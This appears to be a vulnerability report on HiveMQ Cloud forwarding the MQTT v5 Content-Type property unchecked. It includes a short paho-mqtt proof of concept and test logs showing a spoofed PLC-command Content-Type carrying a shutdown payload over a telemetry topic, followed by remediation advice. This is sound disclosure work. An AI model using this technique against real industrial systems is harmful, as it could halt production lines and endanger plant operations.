# MQTT v5 Content-Type Property Forgery (HiveMQ Cloud)

## 1. Vulnerability Description

The MQTT v5.0 specification introduced the Content-Type property (Property Identifier 0x03) on PUBLISH packets. This property is intended to describe the format of the Application Message payload, enabling subscribers to select an appropriate parser or processing pipeline.

HiveMQ Cloud forwards the Content-Type property verbatim from publisher to subscriber without any validation or sanitization. An attacker who can publish to a shared topic can set an arbitrary Content-Type value, causing downstream systems that rely on this property for routing or handler selection to misinterpret the message.

In an ICS/SCADA environment, this enables an attacker to inject a shutdown command on a telemetry topic by setting the Content-Type to a value that triggers the command-processing pipeline (e.g., `application/vnd.factory.plc-command+json`) instead of the expected telemetry pipeline (`application/json`).

- **Platform**: HiveMQ Cloud (Serverless)
- **Protocol**: MQTT v5.0
- **Tested On**: 2026-03-28
- **Status**: VULNERABILITY CONFIRMED

## 2. Root Cause Analysis

The MQTT v5.0 specification (Section 3.3.2.3.9) defines Content-Type as an opaque UTF-8 string that HiveMQ Cloud MUST forward unchanged. The spec does not mandate any broker-side validation of this property. This is a design-level gap in the specification itself.

The root cause is twofold:

1. **Specification gap**: MQTT v5.0 treats Content-Type as a pass-through metadata field with no integrity guarantees. There is no mechanism for a subscriber to verify that the Content-Type was set by a trusted source.

2. **Broker passivity**: HiveMQ Cloud faithfully implements the specification by forwarding Content-Type without restriction. No broker-side policy exists to constrain which Content-Type values a given client may use, or to validate the Content-Type against the actual payload structure.

When downstream systems use Content-Type for dispatch decisions (e.g., routing `application/vnd.factory.plc-command+json` to a PLC command executor), the attacker gains indirect control over the processing pipeline without needing publish access to a dedicated command topic.

## 3. Proof of Concept

The PoC (`poc.py`) uses the `paho-mqtt` library with MQTT v5.0 protocol support.

**Test Architecture**:

- A subscriber connects and subscribes to topic `factory/plc/status` at QoS 1.
- A publisher connects and sends a PUBLISH with a specific Content-Type property.
- The subscriber verifies whether the Content-Type arrives unchanged.

**Test Cases**:

| Test    | Content-Type Sent                              | Payload                                      |
|---------|-------------------------------------------------|----------------------------------------------|
| Control | `application/json`                              | `{"status": "running", "temperature": 72.5}` |
| Attack  | `application/vnd.factory.plc-command+json`      | `{"command": "shutdown", "reason": "emergency stop"}` |

**Key Code Path**:

```python
props = Properties(PacketTypes.PUBLISH)
props.ContentType = content_type
props.PayloadFormatIndicator = 1
pub.publish(TOPIC, payload, qos=1, properties=props)
```

**Execution**:

```
python poc.py --host <hivemq-host> --port 8883 --tls --username <u> --password <p>
```

## 4. Test Results

**Target**: `<redacted>.s1.eu.hivemq.cloud:8883`
**Date**: 2026-03-28T13:02:03Z

### Control Test -- Normal Telemetry

```
Published with Content-Type: 'application/json'
  Payload: {"status": "running", "temperature": 72.5}
Subscriber received:
  Payload:      {"status": "running", "temperature": 72.5}
  Content-Type: application/json
[PASS] Content-Type = 'application/json'
```

### Attack Test -- Spoofed Content-Type

```
Published with Content-Type: 'application/vnd.factory.plc-command+json'
  Payload: {"command": "shutdown", "reason": "emergency stop"}
Subscriber received:
  Payload:      {"command": "shutdown", "reason": "emergency stop"}
  Content-Type: application/vnd.factory.plc-command+json
[PASS] Content-Type = 'application/vnd.factory.plc-command+json'
```

### Summary

| Test    | Result |
|---------|--------|
| Control | PASS   |
| Attack  | PASS   |

**Verdict**: VULNERABILITY CONFIRMED. Both the legitimate and spoofed Content-Type values are forwarded to subscribers without modification.

## 5. Impact Assessment

**Severity**: Medium-High (context-dependent)

- **Content-Type-based routing subversion**: Downstream systems that dispatch messages based on Content-Type will route attacker-crafted payloads to unintended handlers (e.g., PLC command executor instead of telemetry ingestion).
- **Command injection via telemetry topics**: An attacker with publish access to a telemetry topic can inject commands that would normally require access to a dedicated command topic, bypassing topic-level ACL separation.
- **ICS/SCADA impact**: In industrial environments, a spoofed `EMERGENCY_STOP` command routed through a telemetry topic could halt production lines.
- **No authentication of metadata**: Subscribers have no way to distinguish a legitimate Content-Type from a forged one at the MQTT protocol level.

**Prerequisites**:

- Attacker has publish access to at least one topic that a target system subscribes to.
- The target system uses Content-Type for routing or parser selection.

## 6. Remediation Recommendations

1. **Application-layer validation**: Subscribers MUST NOT trust the Content-Type property for security-critical routing decisions. Validate the payload structure independently of the declared Content-Type.

2. **Topic separation with strict ACLs**: Separate command topics from telemetry topics and enforce per-client publish ACLs so that telemetry publishers cannot write to command topics.

3. **Payload signing**: Use application-layer signatures (e.g., HMAC or JWS) to authenticate both the payload and its metadata, including the intended Content-Type.

4. **Broker-side property filtering**: Where supported, configure broker extensions or plugins to strip or validate Content-Type values against a whitelist for sensitive topics.

5. **Defense in depth**: Command-processing pipelines should require additional authentication (e.g., a signed token in the payload) beyond Content-Type matching.

## 7. References

- MQTT v5.0 Specification, Section 3.3.2.3.9 -- Content Type
  https://docs.oasis-open.org/mqtt/mqtt/v5.0/os/mqtt-v5.0-os.html#_Toc3901118
- OASIS MQTT v5.0 Standard (OASIS-OPEN)
- HiveMQ Cloud Documentation: https://www.hivemq.com/cloud/
- CWE-345: Insufficient Verification of Data Authenticity
